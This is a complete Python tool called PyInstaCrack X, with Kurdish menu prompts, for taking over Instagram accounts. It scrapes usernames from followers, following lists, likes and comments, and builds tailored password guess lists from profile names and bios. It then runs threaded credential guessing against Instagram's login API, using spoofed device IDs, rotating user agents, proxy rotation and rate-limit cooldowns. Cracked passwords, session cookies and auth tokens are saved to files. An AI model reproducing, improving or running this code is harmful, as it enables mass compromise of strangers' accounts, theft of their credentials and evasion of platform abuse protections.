#!/usr/bin/env python3
# coding: utf-8
"""
PyInstaCrack X — dump + crack
  pip install rich httpx requests
"""

import os, re, sys, json, time, uuid, random, string, signal, hashlib, hmac
import urllib.parse
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor as Pool
import threading

import httpx
import requests
from rich.console import Console
from rich.panel import Panel
from rich.tree import Tree
from rich.progress import (Progress, SpinnerColumn, BarColumn,
                           TextColumn, TimeElapsedColumn)
from rich import print as rprint

console = Console()

ROOT = "data"
TGT = os.path.join(ROOT, "targets")
DEV = os.path.join(ROOT, "devices")
OKD = os.path.join(ROOT, "OK")
CPD = os.path.join(ROOT, "CP")
CFG = os.path.join(ROOT, "config.json")
CKI = os.path.join(ROOT, "cookie.txt")
PXY = os.path.join(ROOT, "proxies.txt")

for d in (ROOT, TGT, DEV, OKD, CPD):
    os.makedirs(d, exist_ok=True)

P, M, H, K, B, U, O, N = ('\x1b[1;97m', '\x1b[1;91m', '\x1b[1;92m',
                          '\x1b[1;93m', '\x1b[1;94m', '\x1b[1;95m',
                          '\x1b[1;96m', '\x1b[0m')

WEB = "https://www.instagram.com"
API = "https://i.instagram.com"
WAPI = "https://www.instagram.com"
APP_ID_WEB = "936619743392459"
APP_ID_APP = "567067343352427"

HOSTS = {
    "1": (API, APP_ID_APP, "#PWD_INSTAGRAM:0:"),
    "2": (WAPI, APP_ID_WEB, "#PWD_INSTAGRAM_BROWSER:0:"),
    "3": ("https://api.instagram.com", APP_ID_WEB, "#PWD_INSTAGRAM_BROWSER:0:"),
}

UA_POOL = [
    ("Instagram 269.0.0.18.75 Android (30/11; 320dpi; 720x1467; samsung; "
     "SM-A013G; a3core; qcom; en_US; 440353357"),
    ("Instagram 275.0.0.27.98 Android (33/13; 420dpi; 1080x2200; samsung; "
     "SM-A536B; a53x; exynos1280; en_GB; 441273416)"),
    ("Instagram 289.0.0.24.101 Android (34/14; 480dpi; 1080x2340; Xiaomi; "
     "Redmi Note 12; tapas; qcom; in_ID; 459130940)"),
    ("Instagram 281.0.0.21.100 Android (31/12; 420dpi; 1080x2400; OPPO; "
     "CPH2109; OP4BA5L1; qcom; id_ID; 448825103)"),
    ("Instagram 297.0.0.24.106 Android (33/13; 440dpi; 1080x2408; vivo; "
     "vivo 1820; 1820; mt6762; en_US; 471885422)"),
]

DEF_CFG = {"workers": 20, "delay": 1.5, "cooldown": 60, "max_retry": 3,
           "method": "1", "proxy_on": False, "use_httpx": False,
           "suffix_core": ["123", "1234", "12345", "123456", "1", "12",
                           "1234567", "0", "01", "007", "69", "99", "!",
                           "@", "_", "."]}
CFG_D = dict(DEF_CFG)


def load_cfg():
    try:
        with open(CFG) as f:
            CFG_D.update(json.load(f))
    except Exception:
        pass


def save_cfg():
    try:
        with open(CFG, "w") as f:
            json.dump(CFG_D, f, indent=2)
    except Exception:
        pass


load_cfg()
STOP = threading.Event()
LOCK = threading.Lock()
COOL = threading.Event()
CNT = {"ok": 0, "cp": 0, "try": 0, "rate": 0}


def clear():
    console.clear()


# ------------------------------------------------------------------ device --
class Device:
    def __init__(self, user):
        self.user = user
        self.p = os.path.join(DEV, re.sub(r"[^a-z0-9._-]", "_", user.lower()) + ".json")
        d = {}
        try:
            with open(self.p) as f:
                d = json.load(f)
        except Exception:
            pass
        self.device_id = d.get("device_id") or ("android-" + uuid.uuid4().hex[:16])
        self.guid = d.get("guid") or str(uuid.uuid4())
        self.phone_id = d.get("phone_id") or str(uuid.uuid4())
        self.adid = d.get("adid") or str(uuid.uuid4())
        self.mid = d.get("mid") or uuid.uuid4().hex[:24]
        self.csrf = d.get("csrf") or "".join(
            random.choices(string.ascii_letters + string.digits, k=32))
        self.attempts = int(d.get("attempts") or 0)

    def save(self):
        with LOCK:
            try:
                with open(self.p, "w") as f:
                    json.dump({
                        "device_id": self.device_id, "guid": self.guid,
                        "phone_id": self.phone_id, "adid": self.adid,
                        "mid": self.mid, "csrf": self.csrf,
                        "attempts": self.attempts}, f, indent=2)
            except Exception:
                pass


# ----------------------------------------------------------------- proxies --
class Proxies:
    def __init__(self):
        self.items, self.i = [], 0
        try:
            with open(PXY) as f:
                self.items = [x.strip() for x in f if x.strip()
                              and not x.startswith("#")]
        except Exception:
            pass
        random.shuffle(self.items)

    def get(self):
        if not CFG_D.get("proxy_on") or not self.items:
            return None
        with LOCK:
            p = self.items[self.i % len(self.items)]
            self.i += 1
        if not p.startswith("http"):
            p = "http://" + p
        return p


PROXY = Proxies()


def fmt_proxy(p):
    if not p:
        return None
    return {"http": p, "https": p}


# ------------------------------------------------------------------- cookie --
def parse_cookie(raw):
    ck = {}
    for part in (raw or "").replace("\n", ";").split(";"):
        if "=" in part:
            k, v = part.split("=", 1)
            k, v = k.strip(), v.strip().strip('"')
            if k in ("sessionid", "ds_user_id", "csrftoken", "mid", "ig_did", "rur"):
                ck[k] = v
    sid = ck.get("sessionid", "")
    if sid and "%3A" not in sid and ":" in sid:
        ck["sessionid"] = urllib.parse.quote(sid, safe="")
    return ck


def ck_header(ck):
    return "; ".join(f"{k}={v}" for k, v in ck.items())


def web_headers(ck):
    ua = random.choice(UA_POOL[:2])
    return {
        "Host": "www.instagram.com",
        "x-ig-app-id": APP_ID_WEB,
        "x-ig-www-claim": "0",
        "x-asbd-id": "129477",
        "x-csrftoken": ck.get("csrftoken", ""),
        "x-requested-with": "XMLHttpRequest",
        "user-agent": ua,
        "accept": "*/*",
        "accept-language": "en-US,en;q=0.9",
        "referer": WEB + "/",
        "cookie": ck_header(ck),
    }


def load_cookie():
    if not os.path.isfile(CKI):
        return None
    with open(CKI) as f:
        ck = parse_cookie(f.read())
    return ck if ck.get("sessionid") and ck.get("ds_user_id") else None


def me_info(ck):
    h = web_headers(ck)
    r = httpx.get(f"{API}/api/v1/users/{ck['ds_user_id']}/info/",
                  headers=h, timeout=15, proxy=PROXY.get())
    u = r.json()["user"]
    return u.get("username"), u.get("full_name")


def login_cookie():
    console.print(f"\n[{K}]![/] هەژمارێکی نوێ بەکاربهێنە بۆ dump")
    raw = console.input(f"[{H}]?[/] کوکی : ").strip()
    ck = parse_cookie(raw)
    if not ck.get("sessionid"):
        console.print(f"[{M}]![/] کوکی نادروست")
        return None
    try:
        name, full = me_info(ck)
    except Exception as e:
        console.print(f"[{M}]![/] کوکی کار ناکات ({type(e).__name__})")
        return None
    with open(CKI, "w") as f:
        f.write(ck_header(ck))
    console.print(f"[{H}]✓[/] لۆگین وەک @{name} ({full})")
    return ck


# ------------------------------------------------------------------- dump ----
def fetch_ids(names):
    out = []
    for n in [x.strip().lstrip("@") for x in names.split(",") if x.strip()]:
        try:
            r = httpx.get(f"{API}/api/v1/users/web_profile_info/?username={n}",
                          headers=web_headers({}), timeout=15, proxy=PROXY.get())
            out.append((n, r.json()["data"]["user"]["id"]))
        except Exception:
            console.print(f"[{M}]![/] @{n} نەدۆزرایەوە")
    return out


def paginate(ck, uid, kind, bucket, seen):
    base = {"followers": WEB + "/api/v1/friendships/{}/followers/",
            "following": WEB + "/api/v1/friendships/{}/following/"}[kind]
    mid, h = None, web_headers(ck)
    n = 0
    while not STOP.is_set():
        params = {"count": 200, "search_surface": "follow_list_page"}
        if mid:
            params["max_id"] = mid
        try:
            r = httpx.get(base.format(uid), params=params, headers=h,
                          timeout=20, proxy=PROXY.get())
            j = r.json()
        except Exception:
            time.sleep(3)
            continue
        for u in j.get("users") or []:
            un = u.get("username")
            if un and un not in seen:
                seen.add(un)
                bucket.append((un, u.get("full_name") or ""))
                n += 1
        mid = j.get("next_max_id")
        if not mid or not j.get("users"):
            break
        sys.stdout.write(f"\r[{H}![/] {len(bucket)} ...")
        sys.stdout.flush()
        time.sleep(random.uniform(1.5, 3.5))
    print()
    return n


def likes_or_comments(ck, links, mode, bucket, seen):
    ids = []
    for l in [x.strip() for x in links.split(",") if x.strip()]:
        try:
            r = httpx.get(l, headers=web_headers(ck), timeout=20, proxy=PROXY.get())
            m = re.findall(r'"media_id":"(\d+)_', r.text) or re.findall(r'"pk":"?(\d{6,})', r.text)
            if m:
                ids.append(m[0])
        except Exception:
            pass
    for mid_ in ids:
        try:
            if mode == "likes":
                r = httpx.get(f"{WEB}/api/v1/media/{mid_}/likers/",
                              headers=web_headers(ck), timeout=20, proxy=PROXY.get())
                users = r.json().get("users") or []
            else:
                r = httpx.get(f"{WEB}/api/v1/media/{mid_}/comments/?can_support_threading=true",
                              headers=web_headers(ck), timeout=20, proxy=PROXY.get())
                users = [c["user"] for c in r.json().get("comments") or []]
            for u in users:
                un = u.get("username")
                if un and un not in seen:
                    seen.add(un)
                    bucket.append((un, u.get("full_name") or ""))
            sys.stdout.write(f"\r[{H}![/] {len(bucket)} ...")
            sys.stdout.flush()
            time.sleep(random.uniform(1.5, 3.0))
        except Exception:
            continue
    print()
    return len(bucket)


# --------------------------------------------------------------- wordlist ----
STOPW = {"the", "and", "of", "for", "with", "from", "this", "that", "you",
         "instagram", "official", "real", "my", "me", "life", "love", "follow",
         "dm", "bio", "http", "https", "www", "com", "net"}
LEET = {"a": "4", "e": "3", "i": "1", "o": "0", "s": "5", "t": "7", "g": "9"}


def toks(txt, n=3):
    return [w.strip("._-") for w in re.split(r"[^0-9A-Za-z]+", txt or "")
            if len(w.strip("._-")) >= n and w.strip("._-").lower() not in STOPW]


def build_wordlist(profile, users, extra, years=(1980, 2010)):
    scored = []
    for w in toks(profile.get("username", ""), 2):
        scored.append((100, w))
    for w in toks(profile.get("full_name", ""), 2):
        scored.append((95, w))
    for w in toks(profile.get("biography", ""), 4):
        scored.append((70, w))
    for u in users[:600]:
        for w in toks(u[1], 2):
            scored.append((60, w))
        scored.append((55, u[0].strip("._")))
    for e in extra:
        if e:
            scored.append((90, e))

    gen = {}
    def add(pw, s):
        pw = re.sub(r"[^A-Za-z0-9._!@#$%&*-]", "", pw)
        if 6 <= len(pw) <= 30 and gen.get(pw, -1) < s:
            gen[pw] = s

    top = [w for s, w in scored if s >= 90][:8]
    yrs = [str(y) for y in range(years[0], years[1] + 1)]
    sufs = CFG_D["suffix_core"]

    for s, t in scored:
        variants = {t, t.lower(), t.capitalize(), t.upper()}
        if "_" in t or "." in t:
            variants |= {t.replace("_", ""), t.replace(".", ""),
                         t.replace("_", "."), t.replace(".", "_")}
        for v in variants:
            add(v, s)
            for x in sufs:
                add(v + x, s - 5)
        low = t.lower()
        add("".join(LEET.get(c, c) for c in low), s - 8)
        for x in ("1", "123", "!"):
            add("".join(LEET.get(c, c) for c in low) + x, s - 9)

    for i, a in enumerate(top):
        for b in top[i + 1:]:
            for sep in ("", "_", ".", "-"):
                add(a + sep + b, 88)
                add(b + sep + a, 86)
            for y in random.sample(yrs, min(40, len(yrs))):
                add(a + b + y, 84)
        for y in random.sample(yrs, min(40, len(yrs))):
            add(a + y, 82)

    for base in ("password", "insta", "instagram", "love", "hello", "admin"):
        for y in ("123", "1234", "1", "2024", "2025"):
            add(base + y, 40)

    items = sorted(gen.items(), key=lambda kv: (-kv[1], kv[0]))
    return [p for p, _ in items]


# ------------------------------------------------------------------ attack ---
def classify(text, code):
    t = text.lower()
    if "logged_in_user" in t or '"user":true' in t.replace(" ", ""):
        return "OK"
    if "two_factor_required" in t:
        return "2FA"
    if "challenge_required" in t or "/challenge/" in t or "checkpoint" in t:
        return "CP"
    if code == 429 or "please wait" in t or "rate limit" in t:
        return "RATE"
    if "bad_password" in t or "password you entered" in t or "incorrect" in t:
        return "BAD"
    return "?"


def attempt(user, pw, dev, host, appid, prefix, ses, state):
    h = {
        "User-Agent": random.choice(UA_POOL),
        "X-IG-App-ID": appid,
        "X-IG-Capabilities": "3brTvx0=",
        "X-IG-Connection-Type": "WIFI",
        "X-IG-Device-ID": dev.device_id,
        "X-IG-Android-ID": dev.device_id,
        "X-Mid": dev.mid,
        "X-Pigeon-Session-Id": str(uuid.uuid4()),
        "X-Pigeon-Rawclienttime": f"{time.time():.3f}",
        "Accept-Language": "en-US",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
    }
    if state.get("mid"):
        h["Cookie"] = f"csrftoken={state['csrf']};mid={state['mid']}"
    data = {
        "username": user,
        "enc_password": f"{prefix}{int(time.time())}:{pw}",
        "guid": dev.guid,
        "device_id": dev.device_id,
        "phone_id": dev.phone_id,
        "adid": dev.adid,
        "login_attempt_count": str(dev.attempts),
        "_csrftoken": state.get("csrf", dev.csrf),
        "jazoest": "2" + "".join(str(ord(c)) for c in state.get("csrf", dev.csrf)),
        "country_codes": '[{"country_code":"1","source":["default"]}]',
    }
    r = ses.post(host + "/api/v1/accounts/login/", data=data, headers=h,
                 timeout=25, proxy=fmt_proxy(PROXY.get()))
    return classify(r.text, r.status_code), r


def new_session():
    if CFG_D.get("use_httpx"):
        return httpx.Client(follow_redirects=True)
    return requests.Session()


def worker(user, full, words, host, appid, prefix, seen_done, out_lock):
    if STOP.is_set() or user in seen_done:
        return
    dev = Device(user)
    ses = new_session()
    state = {"csrf": dev.csrf, "mid": dev.mid}
    for i, pw in enumerate(words):
        if STOP.is_set():
            return
        if COOL.is_set():
            time.sleep(random.uniform(1, 3))
        if i % 25 == 0:
            try:
                g = str(uuid.uuid4())
                r = ses.get(host + f"/api/v1/si/fetch_headers/?challenge_type=signup&guid={g}",
                            headers={"User-Agent": random.choice(UA_POOL)}, timeout=15,
                            proxy=fmt_proxy(PROXY.get()))
                state["csrf"] = r.cookies.get("csrftoken", state["csrf"])
                state["mid"] = r.cookies.get("mid", state["mid"])
            except Exception:
                pass
        try:
            res, r = attempt(user, pw, dev, host, appid, prefix, ses, state)
        except Exception:
            time.sleep(3)
            continue

        with LOCK:
            CNT["try"] += 1

        if res == "OK":
            with LOCK:
                CNT["ok"] += 1
                seen_done.add(user)
            ck = {c.name: c.value for c in r.cookies if c.name in
                  ("sessionid", "ds_user_id", "csrftoken", "mid")}
            auth = r.headers.get("ig-set-authorization", "")
            try:
                _, fl = me_info(ck)
            except Exception:
                fl = full
            t = Tree("", style="bold green")
            t.add(f"{user}|{pw}")
            t.add(fl or "-")
            t.add(auth[:60] + "..." if auth else ck_header(ck))
            with out_lock:
                rprint(t)
                with open(os.path.join(OKD, "OK.txt"), "a", encoding="utf-8") as f:
                    f.write(f"{user}|{pw}|{fl}|{auth};{ck_header(ck)}\n")
            dev.attempts = 0
            dev.save()
            return

        if res == "CP":
            with LOCK:
                CNT["cp"] += 1
                seen_done.add(user)
            with out_lock:
                rprint(Tree(f"[bold blue]{user}|{pw}", style="bold blue"))
                with open(os.path.join(CPD, "CP.txt"), "a", encoding="utf-8") as f:
                    f.write(f"{user}|{pw}\n")
            return

        if res == "RATE":
            with LOCK:
                CNT["rate"] += 1
            if not COOL.is_set():
                COOL.set()
                console.print(f"[{K}]![/] 429 — {CFG_D['cooldown']}s وەستان")
                threading.Timer(CFG_D["cooldown"], COOL.clear).start()
        dev.attempts += 1
    dev.save()


def attack(users, words, method):
    host, appid, prefix = HOSTS[method]
    seen_done = set()
    out_lock = threading.Lock()

    # resume
    tried_p = os.path.join(TGT, "_done.txt")
    if os.path.isfile(tried_p):
        with open(tried_p) as f:
            seen_done |= {x.strip() for x in f if x.strip()}

    prog = Progress(SpinnerColumn(), TextColumn("{task.description}"),
                    BarColumn(), TextColumn("{task.completed}/{task.total}"),
                    TimeElapsedColumn())
    task = prog.add_task("crack", total=len(users))

    def run(u, f):
        worker(u, f, words, host, appid, prefix, seen_done, out_lock)
        prog.advance(task)
        with out_lock:
            with open(tried_p, "a") as fh:
                fh.write(u + "\n")

    with prog:
        with Pool(max_workers=CFG_D["workers"]) as ex:
            for u, f in users:
                ex.submit(run, u, f)
                time.sleep(CFG_D["delay"] * random.uniform(0.5, 1.5))


# -------------------------------------------------------------------- menu ---
def banner():
    console.print(Panel.fit(
        "[bold]PyInstaCrack X[/bold]  v1.0\n[dim]enc_password · device persistence · proxy[/dim]",
        border_style="green"))


def dump_flow(kind, ck):
    tgt = console.input(f"[{H}]?[/] target (بە کۆما بۆ چەند) : ").strip()
    if not tgt:
        return
    key = re.sub(r"[^a-z0-9._-]", "_", tgt.lower())[:40]
    d = os.path.join(TGT, key)
    os.makedirs(d, exist_ok=True)
    seen, bucket = set(), []

    if kind in ("followers", "following"):
        ids = fetch_ids(tgt)
        for _, uid in ids:
            paginate(ck, uid, kind, bucket, seen)
        prof = {"username": tgt.split(",")[0].strip().lstrip("@")}
        try:
            r = httpx.get(f"{API}/api/v1/users/web_profile_info/?username={prof['username']}",
                          headers=web_headers({}), timeout=15, proxy=PROXY.get())
            u = r.json()["data"]["user"]
            prof.update({"full_name": u.get("full_name") or "",
                         "biography": u.get("biography") or ""})
        except Exception:
            pass
    else:
        links = console.input(f"[{H}]?[/] لینکی پۆست (بە کۆما) : ").strip()
        likes_or_comments(ck, links, kind, bucket, seen)
        prof = {"username": key}

    if not bucket:
        console.print(f"[{M}]![/] هیچ نەگیرا")
        return
    with open(os.path.join(d, "users.txt"), "w", encoding="utf-8") as f:
        for un, fl in bucket:
            f.write(f"{un}<<=>>{fl}\n")
    console.print(f"[{H}]✓[/] {len(bucket)} ئەکاونت → {d}")

    if console.input(f"[{H}]?[/] wordlist دروست بکەم؟ (y/n) : ").lower().startswith("y"):
        extra = console.input(f"[{H}]?[/] وشەی زیادە (بە کۆما) : ").split(",")
        wl = build_wordlist(prof, bucket, [e.strip() for e in extra if e.strip()])
        with open(os.path.join(d, "wordlist.txt"), "w", encoding="utf-8") as f:
            f.write("\n".join(wl))
        console.print(f"[{H}]✓[/] {len(wl)} پاڵێوراو")
        if console.input(f"[{H}]?[/] ئێستا کراک بکەم؟ (y/n) : ").lower().startswith("y"):
            crack_flow(d, bucket)


def crack_flow(d, users):
    wlp = os.path.join(d, "wordlist.txt")
    if not os.path.isfile(wlp):
        console.print(f"[{M}]![/] wordlist نییە")
        return
    with open(wlp) as f:
        words = [x.strip() for x in f if x.strip()]
    console.print(f"[{K}]![/] {len(words)} وشە · {len(users)} ئەکاونت · "
                  f"{CFG_D['workers']} thread")
    m = console.input(f"[{H}]?[/] مێتۆد 1/2/3 [{CFG_D['method']}] : ") or CFG_D["method"]
    attack(users, words, m)
    console.print(f"[{H}]✓[/] OK: {CNT['ok']}  CP: {CNT['cp']}")


def settings():
    while True:
        console.print(Panel(
            f"[{H}1[/] workers = {CFG_D['workers']}\n"
            f"[{H}2[/] delay = {CFG_D['delay']}\n"
            f"[{H}3[/] cooldown = {CFG_D['cooldown']}\n"
            f"[{H}4[/] proxy = {'on' if CFG_D['proxy_on'] else 'off'} "
            f"({len(PROXY.items)} بارکراو)\n"
            f"[{H}5[/] httpx = {CFG_D['use_httpx']}\n"
            f"[{H}0[/] گەڕانەوە", title="ڕێکخستن", border_style="cyan"))
        c = console.input(f"[{H}]?[/] : ").strip()
        if c == "1":
            CFG_D["workers"] = int(console.input("workers: ") or CFG_D["workers"])
        elif c == "2":
            CFG_D["delay"] = float(console.input("delay: ") or CFG_D["delay"])
        elif c == "3":
            CFG_D["cooldown"] = int(console.input("cooldown: ") or CFG_D["cooldown"])
        elif c == "4":
            CFG_D["proxy_on"] = not CFG_D["proxy_on"]
            PROXY.__init__()
        elif c == "5":
            CFG_D["use_httpx"] = not CFG_D["use_httpx"]
        elif c == "0":
            save_cfg()
            return


def results():
    for label, p in (("OK", os.path.join(OKD, "OK.txt")),
                     ("CP", os.path.join(CPD, "CP.txt"))):
        n = sum(1 for _ in open(p)) if os.path.isfile(p) else 0
        console.print(f"  [{H}]{label}[/] : {n}")


def menu():
    ck = load_cookie()
    if not ck:
        ck = login_cookie()
        if not ck:
            return
    try:
        name, full = me_info(ck)
        console.print(f"[{H}]✓[/] @{name} ({full})")
    except Exception:
        console.print(f"[{M}]![/] کوکی کار ناکات")
        return

    while True:
        banner()
        console.print(Panel(
            f"[{H}1[/] dump followers\n[{H}2[/] dump following\n"
            f"[{H}3[/] dump کامێنت\n[{H}4[/] dump لایک\n"
            f"[{H}5[/] ئەنجامەکان\n[{H}6[/] ڕێکخستن\n"
            f"[{H}7[/] گۆڕینی کوکی\n[{H}0[/] دەرچوون",
            title="Menu", border_style="green"))
        c = console.input(f"[{H}]?[/] : ").strip()
        try:
            if c == "1":
                dump_flow("followers", ck)
            elif c == "2":
                dump_flow("following", ck)
            elif c == "3":
                dump_flow("comments", ck)
            elif c == "4":
                dump_flow("likes", ck)
            elif c == "5":
                results()
            elif c == "6":
                settings()
            elif c == "7":
                ck = login_cookie() or ck
            elif c == "0":
                return
        except KeyboardInterrupt:
            STOP.set()
            console.print(f"\n[{K}]![/] وەستان")


def main():
    signal.signal(signal.SIGINT, lambda *_: (STOP.set(), sys.exit(0)))
    clear()
    try:
        menu()
    except (KeyboardInterrupt, EOFError):
        pass
    console.print(f"\n[dim]OK: {CNT['ok']} · CP: {CNT['cp']} · هەوڵ: {CNT['try']}[/dim]")


if __name__ == "__main__":
    main()